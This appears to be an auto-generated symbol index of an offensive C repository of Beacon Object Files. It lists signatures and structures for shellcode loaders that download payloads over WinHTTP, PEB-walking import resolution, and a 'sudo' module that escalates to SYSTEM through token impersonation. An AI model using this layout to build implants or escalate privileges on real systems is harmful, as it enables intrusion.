- `BeaconPrintf` (line 281) `BeaconPrintf(CALLBACK_ERROR, "[-] GetData: __imp_LoadLibraryA o __imp_GetProcAddress es NULL\n");`
- `HINTERNET` (line 289) `typedef HINTERNET (WINAPI *pWinHttpOpen)(LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD);`
- `BOOL` (line 293) `typedef BOOL (WINAPI *pWinHttpSendRequest)(HINTERNET, LPCWSTR, DWORD, LPVOID, DWORD, DWORD, DWORD_PTR);`
- `pWinHttpCloseHandle_fn` (line 324) `pWinHttpCloseHandle_fn(hRequest);`
- `pVirtualFree_fn` (line 340) `pVirtualFree_fn(pszOutBuffer, 0, MEM_RELEASE);`
- `int` (line 443) `typedef int (WINAPI *pMultiByteToWideChar)(UINT, DWORD, LPCSTR, int, LPWSTR, int);`
- `LPVOID` (line 445) `typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);`
- `InitializeObjectAttributes` (line 509) `InitializeObjectAttributes(&ObjectAttributes, NULL, 0, NULL, NULL);`

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 33) `#define WIN32_LEAN_AND_MEAN`
- `NT_SUCCESS` (line 48) `#define NT_SUCCESS(Status)`
- `InitializeObjectAttributes` (line 70) `#define InitializeObjectAttributes(p, n, a, r, s)`
- `WINHTTP_ACCESS_TYPE_DEFAULT_PROXY` (line 261) `#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY`
- `WINHTTP_NO_PROXY_NAME` (line 262) `#define WINHTTP_NO_PROXY_NAME`
- `WINHTTP_NO_PROXY_BYPASS` (line 263) `#define WINHTTP_NO_PROXY_BYPASS`
- `WINHTTP_NO_REFERER` (line 264) `#define WINHTTP_NO_REFERER`
- `WINHTTP_DEFAULT_ACCEPT_TYPES` (line 265) `#define WINHTTP_DEFAULT_ACCEPT_TYPES`
- `WINHTTP_NO_ADDITIONAL_HEADERS` (line 266) `#define WINHTTP_NO_ADDITIONAL_HEADERS`
- `WINHTTP_NO_REQUEST_DATA` (line 267) `#define WINHTTP_NO_REQUEST_DATA`

**Structs:**
- `_CLIENT_ID` (line 51)
- `_UNICODE_STRING` (line 56)
- `_OBJECT_ATTRIBUTES` (line 62)
- `_PEB_LDR_DATA` (line 83) - *================================ ESTRUCTURAS DE PEB (para _GetModuleHandle) ================================*
- `_LDR_MODULE` (line 89)
- `_PEB` (line 105)
- `DATA` (line 255) - *================================ DESCARGA (reutilizada de tu loader) ================================*

**Type_Aliases:**
- `NTSTATUS` (line 46) `typedef LONG NTSTATUS;` - *================================ TIPOS NECESARIOS ================================*
- `UniqueProcess` (line 50) `typedef struct _CLIENT_ID { PVOID UniqueProcess;` - *ifndef NT_SUCCESS define NT_SUCCESS(Status) ((NTSTATUS)(Status) >= 0) endif*
- `Length` (line 55) `typedef struct _UNICODE_STRING { USHORT Length;`
- `Length` (line 61) `typedef struct _OBJECT_ATTRIBUTES { ULONG Length;`
- `Reserved1` (line 83) `typedef struct _PEB_LDR_DATA { BYTE Reserved1[8];` - *================================ ESTRUCTURAS DE PEB (para _GetModuleHandle) ================================*
- `InLoadOrderModuleList` (line 88) `typedef struct _LDR_MODULE { LIST_ENTRY InLoadOrderModuleList;`
- `Reserved1` (line 104) `typedef struct _PEB { BYTE Reserved1[2];`
- `HINTERNET` (line 259) `typedef void* HINTERNET;`

**Variables:**
- `__imp_LoadLibraryA` (line 40) `extern PVOID __imp_LoadLibraryA;` - *================================ IMPORTS DIRECTOS ================================*
- `__imp_GetProcAddress` (line 41) `extern PVOID __imp_GetProcAddress;`

#### `sudo.c`
**Path:** `sudo.c`

**Functions:**
- `my_stricmp` (line 45) `static int my_stricmp(const char* s1, const char* s2)`
- `go` (line 58) `void go(char *args, int alen)`
- `my_stricmp` (line 277) `static int my_stricmp(const char* s1, const char* s2)`
- `go` (line 290) `void go(char *args, int alen)`
- `BeaconPrintf` (line 60) `BeaconPrintf(CALLBACK_OUTPUT, "[SUDO][*] Iniciando escalada a SYSTEM mediante impersonación...\n");`
- `BOOL` (line 80) `typedef BOOL (WINAPI *pOpenProcessToken_t)(HANDLE, DWORD, PHANDLE);` - *Resolver APIs necesarias desde advapi32.dll*
- `PUCHAR` (line 83) `typedef PUCHAR (WINAPI *pGetSidSubAuthorityCount_t)(PSID);`
- `pCloseHandle` (line 93) `pCloseHandle((HANDLE)hAdvapi32);`
- `HANDLE` (line 104) `typedef HANDLE (WINAPI *pCreateToolhelp32Snapshot_t)(DWORD, DWORD);`
- `LPVOID` (line 109) `typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);`
- `pGetTokenInformation` (line 187) `pGetTokenInformation(hPrimaryToken, TokenUser, NULL, 0, &dwSize);`
- `pVirtualFree` (line 206) `pVirtualFree(pBuf, 0, MEM_RELEASE);`

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 20) `#define WIN32_LEAN_AND_MEAN`
- `TH32CS_SNAPPROCESS` (line 30) `#define TH32CS_SNAPPROCESS`
- `TH32CS_SNAPPROCESS` (line 262) `#define TH32CS_SNAPPROCESS`

**Structs:**
- `tagPROCESSENTRY32` (line 33)
- `tagPROCESSENTRY32` (line 265)

**Type_Aliases:**
- `dwSize` (line 32) `typedef struct tagPROCESSENTRY32 { DWORD dwSize;` - *define TH32CS_SNAPPROCESS 0x00000002*
- `dwSize` (line 264) `typedef struct tagPROCESSENTRY32 { DWORD dwSize;` - *define TH32CS_SNAPPROCESS 0x00000002*

**Variables:**
- `__imp_LoadLibraryA` (line 25) `extern PVOID __imp_LoadLibraryA;` - *Símbolos garantizados en g_symbol_table*
- `__imp_GetProcAddress` (line 26) `extern PVOID __imp_GetProcAddress;`
- `__imp_CloseHandle` (line 27) `extern PVOID __imp_CloseHandle;`
- `__imp_ImpersonateLoggedOnUser` (line 28) `extern PVOID __imp_ImpersonateLoggedOnUser;`
- `__imp_RevertToSelf` (line 29) `extern PVOID __imp_RevertToSelf;`
- `__imp_LoadLibraryA` (line 257) `extern PVOID __imp_LoadLibraryA;` - *Símbolos garantizados en g_symbol_table*
- `__imp_GetProcAddress` (line 258) `extern PVOID __imp_GetProcAddress;`
- `__imp_CloseHandle` (line 259) `extern PVOID __imp_CloseHandle;`
- `__imp_ImpersonateLoggedOnUser` (line 260) `extern PVOID __imp_ImpersonateLoggedOnUser;`
- `__imp_RevertToSelf` (line 261) `extern PVOID __imp_RevertToSelf;`

### H (1 files)

#### `beacon.h`
**Path:** `beacon.h`
**File Doc:** *ifndef BEACON_H define BEACON_H  include <windows.h>*

**Imported by:** `getsystem.c`, `loader.c`, `loader_fluc.c`, `shellcodeloader.c`, `sudo.c`

**Macros:**
- `BEACON_H` (line 2) `#define BEACON_H`
- `CALLBACK_OUTPUT` (line 21) `#define CALLBACK_OUTPUT`
- `CALLBACK_ERROR` (line 23) `#define CALLBACK_ERROR`

**Structs:**
- `datap` (line 6)

### SH (1 files)

#### `build.sh`
**Path:** `build.sh`

*No symbols extracted*
